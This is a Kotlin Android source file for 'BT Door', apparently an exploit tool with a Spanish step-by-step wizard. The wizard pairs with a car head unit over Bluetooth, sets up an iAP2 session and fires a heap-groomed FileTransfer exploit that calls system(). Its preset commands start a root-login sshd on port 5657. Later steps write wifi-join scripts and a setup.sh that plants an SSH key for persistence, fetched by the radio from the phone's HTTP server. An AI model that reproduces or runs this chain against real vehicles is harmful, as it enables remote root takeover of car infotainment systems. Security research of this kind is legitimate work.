package com.toyobaru.btdoor

import android.app.Activity
import android.app.AlertDialog
import android.content.ClipData
import android.content.ClipboardManager
import android.content.Intent
import android.os.Bundle
import android.provider.Settings
import android.view.View
import android.widget.AdapterView
import android.widget.ArrayAdapter
import android.widget.Button
import android.widget.CheckBox
import android.widget.EditText
import android.widget.ProgressBar
import android.widget.Spinner
import android.widget.TextView
import com.toyobaru.btdoor.bt.BtHelpers
import com.toyobaru.btdoor.bt.RfcommLink
import com.toyobaru.btdoor.guide.StepStatus
import com.toyobaru.btdoor.guide.Steps
import com.toyobaru.btdoor.guide.WizardState
import com.toyobaru.btdoor.iap2.ExploitRunner
import com.toyobaru.btdoor.iap2.FtDatagram
import com.toyobaru.btdoor.iap2.Iap2Link
import com.toyobaru.btdoor.iap2.Iap2Session
import com.toyobaru.btdoor.post.HttpScriptServer
import com.toyobaru.btdoor.post.ScriptGen
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale
import java.util.UUID

/**
 * UI del asistente paso a paso (guide/WizardState + guide/Steps). La lógica de
 * protocolo vive en bt/ e iap2/ sin cambios; aquí solo vinculación y guía.
 */
class MainActivity : Activity() {
    private val ts = SimpleDateFormat("HH:mm:ss.SSS", Locale.US)

    private lateinit var wizard: WizardState
    private val hintOverride = HashMap<String, String>()

    private lateinit var tvLog: TextView
    private lateinit var tvProgress: TextView
    private lateinit var pbProgress: ProgressBar
    private lateinit var btnPrev: Button
    private lateinit var btnNext: Button
    private lateinit var llLog: View
    private lateinit var spinnerDevices: Spinner
    private lateinit var etCustomUuids: EditText
    private lateinit var etChannel: EditText
    private lateinit var etHexTx: EditText
    private lateinit var etCommand: EditText
    private lateinit var etSystem: EditText
    private lateinit var etGroom: EditText
    private lateinit var etDataCtrl: EditText
    private lateinit var etAttempts: EditText
    private lateinit var etSsid: EditText
    private lateinit var etPsk: EditText
    private lateinit var etIface: EditText
    private lateinit var etPubkey: EditText
    private lateinit var etPort: EditText
    private lateinit var tvConnStatus: TextView
    private lateinit var tvSessionStatus: TextView
    private lateinit var tvExploitStatus: TextView
    private lateinit var tvRounds: TextView
    private lateinit var tvSetupPreview: TextView
    private lateinit var tvServerLog: TextView
    private lateinit var tvPhoneIps: TextView
    private lateinit var btnServer: Button
    private lateinit var btnConnectWinner: Button

    private lateinit var link: RfcommLink
    private lateinit var session: Iap2Session
    private lateinit var httpServer: HttpScriptServer
    private var sessionActive = false
    private var serverRunning = false
    private var oracleHit = false
    private var bonded: List<android.bluetooth.BluetoothDevice> = emptyList()
    private var winnerUuid: UUID? = null

    private fun log(msg: String) {
        val line = "[${ts.format(Date())}] $msg"
        runOnUiThread {
            val cur = tvLog.text.toString()
            val capped = if (cur.length > 400_000) cur.substring(cur.length - 200_000) else cur
            tvLog.text = capped + line + "\n"
        }
    }

    private fun logRxHex(bytes: ByteArray) {
        log("RX ${bytes.size}B: ${BtHelpers.bytesToHex(bytes)} | ${Iap2Link.describeRaw(bytes)}")
    }

    private fun ui(block: () -> Unit) = runOnUiThread(block)

    private fun resId(name: String): Int = resources.getIdentifier(name, "id", packageName)

    /** Vincula los checkboxes cb_<paso>_<item> del layout con el estado del wizard. */
    private fun bindChecks(stepId: String) {
        for (item in Steps.CHECK_ITEMS[stepId] ?: emptyList()) {
            val rid = resId("cb_${stepId}_$item")
            if (rid == 0) continue
            val cb = findViewById<CheckBox>(rid)
            cb.isChecked = wizard.isChecked(stepId, item)
            cb.setOnCheckedChangeListener { _, v ->
                wizard.setCheck(stepId, item, v)
                render()
            }
        }
    }

    /** Auto-marca un check desde un evento real (conexión, NORMAL, disparo…). */
    private fun autoCheck(stepId: String, item: String) {
        if (wizard.isChecked(stepId, item)) return
        wizard.setCheck(stepId, item, true)
        val rid = resId("cb_${stepId}_$item")
        if (rid != 0) findViewById<CheckBox>(rid).isChecked = true
        render()
    }

    private fun hint(stepId: String, text: String) {
        hintOverride[stepId] = text
        render()
    }

    private fun render() {
        tvProgress.text = wizard.progressLabel()
        pbProgress.progress = (wizard.progressFraction() * 100).toInt()
        for ((i, s) in wizard.stepsList.withIndex()) {
            findViewById<View>(resId("step_${s.id}")).visibility =
                if (i == wizard.index) View.VISIBLE else View.GONE
            val st = findViewById<TextView>(resId("st_${s.id}"))
            st.text = when (wizard.status(s.id)) {
                StepStatus.DONE -> "✅ Hecho"
                StepStatus.ACTIVE ->
                    if (wizard.satisfied(s)) "🔵 En curso — listo para «Siguiente ▶»" else "🔵 En curso"
                StepStatus.PENDING -> "⬜ Pendiente"
            }
            findViewById<TextView>(resId("th_${s.id}")).text =
                hintOverride[s.id] ?: Steps.HINT[s.id] ?: ""
        }
        btnPrev.isEnabled = !wizard.isFirst
        val sat = wizard.satisfiedCurrent()
        btnNext.isEnabled = sat && !wizard.isLast
        btnNext.text = when {
            wizard.isLast -> "Fin — copia la evidencia del log"
            sat -> "Siguiente ▶"
            else -> "Completa los checks de este paso"
        }
    }

    @android.annotation.SuppressLint("MissingPermission")
    private fun refreshDevices() {
        val ad = BtHelpers.adapter(this)
        bonded = if (ad != null && ad.isEnabled) {
            try {
                ad.bondedDevices?.toList() ?: emptyList()
            } catch (t: Throwable) {
                log("bondedDevices: ${t.javaClass.simpleName}: ${t.message}")
                emptyList()
            }
        } else {
            emptyList()
        }
        val names = bonded.map { "${it.name ?: "?"} (${it.address})" }
        spinnerDevices.adapter = ArrayAdapter(this, android.R.layout.simple_spinner_item, names)
        log("pareados: ${names.size}")
        if (names.isEmpty()) {
            hint("pair", "No hay dispositivos pareados — empareja la radio primero (arriba).")
        }
    }

    private fun selectedDevice(): android.bluetooth.BluetoothDevice? {
        val i = spinnerDevices.selectedItemPosition
        if (i < 0 || i >= bonded.size) {
            log("selecciona un dispositivo pareado primero")
            return null
        }
        return bonded[i]
    }

    private fun probeUuids(): List<UUID> {
        val out = ArrayList(BtHelpers.DEFAULT_PROBE)
        val custom = etCustomUuids.text.toString().trim()
        if (custom.isNotEmpty()) {
            for (part in custom.split(",")) {
                val t = part.trim()
                if (t.isEmpty()) continue
                try {
                    out.add(UUID.fromString(t))
                } catch (x: Throwable) {
                    log("UUID custom inválido: $t")
                }
            }
        }
        return out
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)

        // ── wizard + restauración de progreso ──
        wizard = WizardState(Steps.defs())
        val prefs = getSharedPreferences("wizard", MODE_PRIVATE)
        wizard.importChecks(prefs.getStringSet("checks", emptySet()) ?: emptySet())
        wizard.restoreIndex(prefs.getInt("index", 0))

        // ── views ──
        tvLog = findViewById(R.id.tv_log)
        tvProgress = findViewById(R.id.tv_progress)
        pbProgress = findViewById(R.id.pb_progress)
        btnPrev = findViewById(R.id.btn_prev)
        btnNext = findViewById(R.id.btn_next)
        llLog = findViewById(R.id.ll_log)
        spinnerDevices = findViewById(R.id.spinner_devices)
        etCustomUuids = findViewById(R.id.et_custom_uuids)
        etChannel = findViewById(R.id.et_channel)
        etHexTx = findViewById(R.id.et_hex_tx)
        etCommand = findViewById(R.id.et_command)
        etSystem = findViewById(R.id.et_system)
        etGroom = findViewById(R.id.et_groom)
        etDataCtrl = findViewById(R.id.et_datactrl)
        etAttempts = findViewById(R.id.et_attempts)
        etSsid = findViewById(R.id.et_ssid)
        etPsk = findViewById(R.id.et_psk)
        etIface = findViewById(R.id.et_iface)
        etPubkey = findViewById(R.id.et_pubkey)
        etPort = findViewById(R.id.et_port)
        tvConnStatus = findViewById(R.id.tv_conn_status)
        tvSessionStatus = findViewById(R.id.tv_session_status)
        tvExploitStatus = findViewById(R.id.tv_exploit_status)
        tvRounds = findViewById(R.id.tv_rounds)
        tvSetupPreview = findViewById(R.id.tv_setup_preview)
        tvServerLog = findViewById(R.id.tv_server_log)
        tvPhoneIps = findViewById(R.id.tv_phone_ips)
        btnServer = findViewById(R.id.btn_server)
        btnConnectWinner = findViewById(R.id.btn_connect_winner)

        // textos guía (una vez)
        for ((sid, text) in Steps.INSTR) {
            val rid = resId("ti_$sid")
            if (rid != 0) findViewById<TextView>(rid).text = text
        }
        for (s in wizard.stepsList) bindChecks(s.id)

        // ── lógica subyacente (sin cambios de protocolo) ──
        link = RfcommLink(this) { log(it) }
        session = Iap2Session(link) { log(it) }
        httpServer = HttpScriptServer { log(it) }

        link.onBytes = { b ->
            logRxHex(b)
            if (sessionActive) session.feed(b)
        }
        link.onDisconnected = { ui { tvConnStatus.text = "desconectado" } }
        link.onConnected = {
            ui {
                tvConnStatus.text = "conectado"
                hint("canal", "Canal abierto. Continúa al paso de DETECT/sesión.")
                autoCheck("canal", "conectado")
            }
        }

        httpServer.onRequest = { entry ->
            ui {
                tvServerLog.text = tvServerLog.text.toString() + entry + "\n"
                if (!oracleHit) {
                    oracleHit = true
                    hint("post", "✅ ORÁCULO: la radio hizo una petición HTTP — canal de vuelta " +
                        "end-to-end confirmado. Anótalo en la evidencia (paso 7).")
                    wizard.setStatus("post", StepStatus.DONE)
                    render()
                }
            }
        }

        session.onStateChanged = { s ->
            ui {
                val ft = if (session.ftSessionId < 0) "auto" else Iap2Link.hex2(session.ftSessionId)
                tvSessionStatus.text = "sesión: $s  ftSession=0x$ft"
                if (s == Iap2Session.State.NORMAL) {
                    hint("sesion", "NORMAL alcanzado — enlace listo para FileTransfer. " +
                        "Continúa al exploit.")
                    autoCheck("sesion", "normal")
                }
                render()
            }
        }

        // ── permisos ──
        val perms = BtHelpers.runtimePermissionsToRequest()
        if (perms.isNotEmpty() && !BtHelpers.hasBtPermissions(this)) {
            requestPermissions(perms, 1)
        }

        // ── navegación del asistente ──
        btnPrev.setOnClickListener { if (wizard.back()) render() }
        btnNext.setOnClickListener { if (wizard.next()) render() }
        val btnLogToggle = findViewById<Button>(R.id.btn_log_toggle)
        btnLogToggle.setOnClickListener {
            val show = llLog.visibility != View.VISIBLE
            llLog.visibility = if (show) View.VISIBLE else View.GONE
            btnLogToggle.text = if (show) "Ocultar log ▲" else "Ver log ▼"
        }
        findViewById<Button>(R.id.btn_copy_log).setOnClickListener {
            val cm = getSystemService(CLIPBOARD_SERVICE) as ClipboardManager
            cm.setPrimaryClip(ClipData.newPlainText("bt-door-log", tvLog.text))
            log("log copiado al portapapeles (${tvLog.text.length} chars)")
        }
        findViewById<Button>(R.id.btn_clear_log).setOnClickListener { tvLog.text = "" }
        bindAdv("btn_adv_canal", "ll_adv_canal")
        bindAdv("btn_adv_sesion", "ll_adv_sesion")
        bindAdv("btn_adv_expl", "ll_adv_expl")
        bindAdv("btn_adv_post", "ll_adv_post")

        // ── paso 2: emparejado ──
        spinnerDevices.onItemSelectedListener = object : AdapterView.OnItemSelectedListener {
            override fun onItemSelected(parent: AdapterView<*>?, view: View?, position: Int, id: Long) {
                if (position in bonded.indices) autoCheck("pair", "seleccion")
            }
            override fun onNothingSelected(parent: AdapterView<*>?) {}
        }
        findViewById<Button>(R.id.btn_refresh_devices).setOnClickListener { refreshDevices() }
        findViewById<Button>(R.id.btn_pair_settings).setOnClickListener {
            try {
                startActivity(Intent(Settings.ACTION_BLUETOOTH_SETTINGS))
            } catch (t: Throwable) {
                log("ajustes BT: ${t.message}")
            }
        }

        // ── paso 3: canal ──
        findViewById<Button>(R.id.btn_listen_caff).setOnClickListener {
            Thread {
                val ok = link.listen(BtHelpers.UUID_IAP2_ACC, "iAP2-acc")
                ui {
                    tvConnStatus.text = if (ok) "escuchando …cacaff" else "listen falló (ver log)"
                    if (!ok) hint("canal", "El listen falló — mira el log; puede que la radio " +
                        "no registre ese UUID. Prueba …cafe o la sonda.")
                }
            }.start()
        }
        findViewById<Button>(R.id.btn_listen_cafe).setOnClickListener {
            Thread {
                val ok = link.listen(BtHelpers.UUID_IAP2_DEV, "iAP2-dev")
                ui {
                    tvConnStatus.text = if (ok) "escuchando …cafe" else "listen falló (ver log)"
                    if (!ok) hint("canal", "El listen falló — mira el log; prueba …cacaff o la sonda.")
                }
            }.start()
        }
        findViewById<Button>(R.id.btn_probe_uuids).setOnClickListener {
            val dev = selectedDevice() ?: return@setOnClickListener
            val uuids = probeUuids()
            hint("canal", "Sonda en curso… mira el log (OK/fail por UUID).")
            Thread {
                val res = link.probe(dev, uuids)
                ui {
                    val winner = res.firstOrNull { it.second == "OK" }?.first
                    if (winner != null) {
                        winnerUuid = winner
                        btnConnectWinner.visibility = View.VISIBLE
                        btnConnectWinner.text = "Conectar con UUID ganador (…${winner.toString().takeLast(12)})"
                        hint("canal", "UUID ganador: $winner — pulsa «Conectar con UUID ganador» " +
                            "y anótalo para la evidencia.")
                    } else {
                        winnerUuid = null
                        btnConnectWinner.visibility = View.GONE
                        hint("canal", "Ningún UUID respondió (gap #1 esperado en Denso). Prueba el " +
                            "modo escucha —la radio debe iniciar— o, si ya registraste la evidencia " +
                            "en el log, marca «sin resultado» y continúa.")
                    }
                }
            }.start()
        }
        btnConnectWinner.setOnClickListener {
            val dev = selectedDevice() ?: return@setOnClickListener
            val w = winnerUuid
            if (w == null) {
                log("sin UUID ganador — ejecuta la sonda primero")
                return@setOnClickListener
            }
            Thread {
                val ok = link.connectUuid(dev, w)
                ui { tvConnStatus.text = if (ok) "conectado ($w)" else "falló conectar $w" }
            }.start()
        }
        findViewById<Button>(R.id.btn_connect_channel).setOnClickListener {
            val dev = selectedDevice() ?: return@setOnClickListener
            val ch = etChannel.text.toString().toIntOrNull()
            if (ch == null) {
                log("canal inválido")
                return@setOnClickListener
            }
            Thread {
                val ok = link.connectChannelHidden(dev, ch)
                ui { tvConnStatus.text = if (ok) "conectado canal $ch" else "falló canal $ch" }
            }.start()
        }
        findViewById<Button>(R.id.btn_disconnect).setOnClickListener {
            link.close()
            sessionActive = false
            ui { tvConnStatus.text = "desconectado" }
            log("socket cerrado")
        }

        // ── paso 4: DETECT + sesión ──
        findViewById<Button>(R.id.btn_send_detect).setOnClickListener {
            val ok = link.send(Iap2Link.DETECT_MARKER)
            log("TX DETECT FF 55 02 00 EE 10 (ok=$ok)")
            hint("sesion", if (ok) "DETECT enviado — ¿hay RX de la radio en el log? " +
                "Si no, mira las opciones avanzadas (dataControl 00) o registra la evidencia."
            else "Sin socket conectado — vuelve al paso del canal.")
        }
        findViewById<CheckBox>(R.id.cb_initiate_detect).setOnCheckedChangeListener { _, v ->
            session.initiateDetect = v
            log(if (v) "modo DETECT: el móvil inicia (reintento 1 s)"
            else "modo DETECT: se espera el de la radio (eco único)")
        }
        findViewById<Button>(R.id.btn_start_session).setOnClickListener {
            if (!link.running) {
                log("AVISO: sin socket RFCOMM conectado — la sesión no tendrá pipe")
                hint("sesion", "No hay canal conectado — vuelve al paso anterior.")
            }
            val dc = etDataCtrl.text.toString().trim().removePrefix("0x").removePrefix("0X")
                .toIntOrNull(16)
            if (dc != null && dc in 0..255) {
                session.dataControl = dc
                log("dataControl DATA = 0x${Iap2Link.hex2(dc)}")
            } else {
                log("dataControl hex inválido ('$dc') — se mantiene 0x${Iap2Link.hex2(session.dataControl)}")
            }
            sessionActive = true
            session.start()
        }
        findViewById<Button>(R.id.btn_stop_session).setOnClickListener {
            sessionActive = false
            session.stop()
        }
        findViewById<Button>(R.id.btn_send_hex).setOnClickListener {
            try {
                val b = BtHelpers.hexToBytes(etHexTx.text.toString())
                val ok = link.send(b)
                log("TX ${b.size}B hex (ok=$ok): ${BtHelpers.bytesToHex(b)}")
            } catch (t: Throwable) {
                log("hex inválido: ${t.message}")
            }
        }

        // ── paso 5: exploit ──
        findViewById<Button>(R.id.btn_preset_sshd).setOnClickListener {
            etCommand.setText("/usr/sbin/sshd -p 5657 -o PermitRootLogin=yes")
        }
        findViewById<Button>(R.id.btn_preset_marker).setOnClickListener {
            etCommand.setText("touch /home/root/pwned_iap2")
        }
        findViewById<Button>(R.id.btn_preset_id).setOnClickListener {
            etCommand.setText("id > /home/root/pwned_iap2")
        }
        findViewById<Button>(R.id.btn_run_exploit).setOnClickListener {
            AlertDialog.Builder(this)
                .setTitle("⚠ Exploit — confirmar seguridad")
                .setMessage("Unidad propia, coche parado o banco, RAM-only (si falla, ~3 min " +
                    "apagada y se recupera sola).\n\nLa app NUNCA flashea. La persistencia " +
                    "(paso 6) requiere backup verificado previo de ESA unidad.\n\n¿Ejecutar la cadena FT?")
                .setPositiveButton("Ejecutar") { _, _ ->
                    autoCheck("exploit", "seguro")
                    runExploit()
                }
                .setNegativeButton("Cancelar", null)
                .show()
        }

        // ── paso 6: post ──
        findViewById<Button>(R.id.btn_gen_rounds).setOnClickListener { genRounds() }
        findViewById<Button>(R.id.btn_gen_setup).setOnClickListener { genSetup() }
        btnServer.setOnClickListener { toggleServer() }

        tvPhoneIps.text = "IPs del teléfono: " + BtHelpers.ipv4List().joinToString(", ")
        refreshDevices()
        log("BT Door asistente listo — permisos BT OK=${BtHelpers.hasBtPermissions(this)}")
        render()
    }

    override fun onPause() {
        super.onPause()
        getSharedPreferences("wizard", MODE_PRIVATE).edit()
            .putInt("index", wizard.index)
            .putStringSet("checks", wizard.exportChecks())
            .apply()
    }

    private fun bindAdv(btnId: String, llId: String) {
        val b = findViewById<Button>(resId(btnId))
        val ll = findViewById<View>(resId(llId))
        b.setOnClickListener {
            val show = ll.visibility != View.VISIBLE
            ll.visibility = if (show) View.VISIBLE else View.GONE
            b.text = if (show) "⚙ Ocultar avanzadas" else "⚙ Opciones avanzadas"
        }
    }

    private fun runExploit() {
        val cmd = etCommand.text.toString()
        FtDatagram.validateCommand(cmd)?.let {
            tvExploitStatus.text = "comando inválido: $it"
            hint("exploit", "Comando inválido: $it — usa un preset o texto libre ≤55 caracteres ASCII.")
            return
        }
        val sysHex = etSystem.text.toString().trim().removePrefix("0x").removePrefix("0X")
        val sys = try {
            sysHex.toLong(16)
        } catch (t: Throwable) {
            tvExploitStatus.text = "&system hex inválido"
            return
        }
        val groom = etGroom.text.toString().toIntOrNull() ?: 200
        val attempts = etAttempts.text.toString().toIntOrNull() ?: 3
        if (session.state != Iap2Session.State.NORMAL) {
            tvExploitStatus.text = "sesión no NORMAL (${session.state}) — inicia la sesión iAP2 primero"
            hint("exploit", "La sesión no está en NORMAL (${session.state}) — vuelve al paso 4 " +
                "y logra NEGOTIATE→NORMAL antes de disparar.")
            return
        }
        tvExploitStatus.text = "ejecutando…"
        hint("exploit", "Cadena FT en curso — el disparo es a ciegas; al terminar verifica " +
            "oráculo (paso 6) o DLT.")
        val cfg = ExploitRunner.Config(
            command = cmd, systemAddr = sys, groomCount = groom, attempts = attempts
        )
        ExploitRunner(session) { log(it) }.run(cfg) { outcome ->
            val msg = when (outcome) {
                is ExploitRunner.Outcome.LinkNotNormal -> "ABORT: sesión ≠ NORMAL"
                is ExploitRunner.Outcome.CommandInvalid -> "ABORT: comando inválido: ${outcome.reason}"
                is ExploitRunner.Outcome.BadConfig -> "ABORT: ${outcome.reason}"
                is ExploitRunner.Outcome.Fired ->
                    "DISPARADO: ${outcome.attemptsUsed} intentos, ${outcome.datagrams} datagramas " +
                        "(tids ${outcome.tids}) — comprueba oráculos (DLT/hotspot/HTTP)"
            }
            ui {
                tvExploitStatus.text = msg
                when (outcome) {
                    is ExploitRunner.Outcome.Fired -> {
                        wizard.setStatus("exploit", StepStatus.DONE)
                        hint("exploit", "DISPARADO — verifica el oráculo (paso 6) o el DLT. " +
                            "Si el comando era sshd y la radio sigue viva: SSH root :5657.")
                    }
                    else -> hint("exploit", "No disparó ($msg) — revisa el log; sube intentos " +
                        "(avanzadas) si la adyacencia no convergió (gap #7).")
                }
            }
            log("exploit: $msg")
        }
    }

    private fun wifiCfgFromUi(): ScriptGen.WifiConfig? {
        val ssid = etSsid.text.toString()
        val psk = etPsk.text.toString()
        val iface = etIface.text.toString().ifEmpty { "mlan0" }
        val ips = BtHelpers.ipv4List()
        val ip = ips.firstOrNull()
        if (ip == null) {
            log("sin IP del teléfono — activa WiFi/hotspot primero")
            hint("post", "El teléfono no tiene IP — activa WiFi o hotspot y reintenta.")
            return null
        }
        val port = etPort.text.toString().toIntOrNull() ?: ScriptGen.DEFAULT_PORT
        return ScriptGen.WifiConfig(ssid, psk, iface, ip, port)
    }

    private fun genRounds() {
        val cfg = wifiCfgFromUi() ?: return
        val rounds = ScriptGen.wifiJoinRounds(cfg)
        val sb = StringBuilder()
        rounds.forEachIndexed { i, r ->
            val err = ScriptGen.checkCmd(r)
            sb.append("R").append(i + 1).append(" [").append(r.length).append(" chars] ")
                .append(if (err == null) "OK\n" else "EXCEDE: $err\n")
                .append("  ").append(r).append("\n")
        }
        ScriptGen.validateRounds(rounds)?.let { sb.append("AVISO: ").append(it).append("\n") }
        sb.append("Nota: cada round = un system() ≤55 chars; el re-trigger multiround " +
            "en la misma sesión viva es [GAP banco E.4].")
        tvRounds.text = sb.toString()
        httpServer.wifiScript = { ScriptGen.wifiScript(cfg) }
        log("rounds wifi-join generados (ip=${cfg.phoneIp} port=${cfg.port} iface=${cfg.iface})")
        hint("post", "Rounds generados — cópialos y envÍalos desde el paso 5 uno a uno " +
            "(cada round = un system() ≤55). También quedan servidos en /wifi.sh.")
    }

    private fun genSetup() {
        val pk = etPubkey.text.toString().trim()
        ScriptGen.validatePubkey(pk)?.let {
            tvSetupPreview.text = "pubkey inválida: $it"
            return
        }
        val cfg = wifiCfgFromUi() ?: ScriptGen.WifiConfig("", "", "mlan0", "192.168.1.1")
        try {
            val sh = ScriptGen.setupSh(cfg, pk)
            tvSetupPreview.text = sh
            httpServer.setupScript = { sh }
            log("setup.sh generado (${sh.length} chars) — el servidor lo sirve en /setup.sh")
            hint("post", "setup.sh generado y listo en /setup.sh — activa el servidor y espera " +
                "la petición de la radio (oráculo). Recordatorio: deja persistencia; solo con " +
                "backup verificado previo.")
        } catch (e: IllegalArgumentException) {
            tvSetupPreview.text = "error: ${e.message}"
        }
    }

    private fun toggleServer() {
        if (serverRunning) {
            httpServer.stop()
            serverRunning = false
            btnServer.text = "Servidor ON"
        } else {
            val port = etPort.text.toString().toIntOrNull() ?: ScriptGen.DEFAULT_PORT
            if (httpServer.start(port)) {
                serverRunning = true
                btnServer.text = "Servidor OFF"
                tvServerLog.text = "oráculo: peticiones HTTP de la HU ↓\n"
                hint("post", "Servidor ON en :$port — cada GET de la radio prueba el canal " +
                    "de vuelta end-to-end.")
            } else {
                log("el servidor no pudo escuchar en :$port")
            }
        }
    }
}